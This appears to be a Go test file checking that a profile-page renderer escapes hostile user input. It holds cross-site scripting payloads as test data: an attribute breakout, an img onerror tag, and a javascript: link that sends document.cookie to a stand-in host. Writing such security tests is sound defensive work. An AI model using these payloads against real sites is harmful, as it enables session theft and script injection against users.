package escapecontexts

import (
	"strings"
	"testing"
)

func render(t *testing.T, p Profile) string {
	t.Helper()
	var b strings.Builder
	if err := Render(&b, p); err != nil {
		t.Fatalf("Render: %v", err)
	}
	return b.String()
}

func TestRenderPlain(t *testing.T) {
	got := render(t, Profile{Name: "Ada", Website: "https://example.com/ada", Bio: "Writes compilers."})
	for _, want := range []string{`<h1 title="Ada">Ada</h1>`, `href="https://example.com/ada"`, `<p>Writes compilers.</p>`} {
		if !strings.Contains(got, want) {
			t.Errorf("profile page lacks %s:\n%s", want, got)
		}
	}
}

func TestRenderHostile(t *testing.T) {
	got := render(t, Profile{
		Name:    `Mallory" onmouseover="alert(1)`,
		Website: "javascript:fetch('//evil.invalid?c='+document.cookie)",
		Bio:     `<img src=x onerror="alert(document.cookie)">`,
	})
	if strings.Contains(got, "javascript:") {
		t.Errorf("the website link runs script when clicked:\n%s\na template.URL is trusted, so html/template does not check its scheme", got)
	}
	if strings.Contains(got, "<img") {
		t.Errorf("the bio was written as raw HTML:\n%s\na template.HTML is trusted, so html/template does not escape it", got)
	}
	if strings.Contains(got, `" onmouseover=`) {
		t.Errorf("the name broke out of the title attribute:\n%s", got)
	}
	if !strings.Contains(got, `href="#ZgotmplZ"`) {
		t.Errorf("want the unsafe URL replaced with #ZgotmplZ, got:\n%s", got)
	}
}
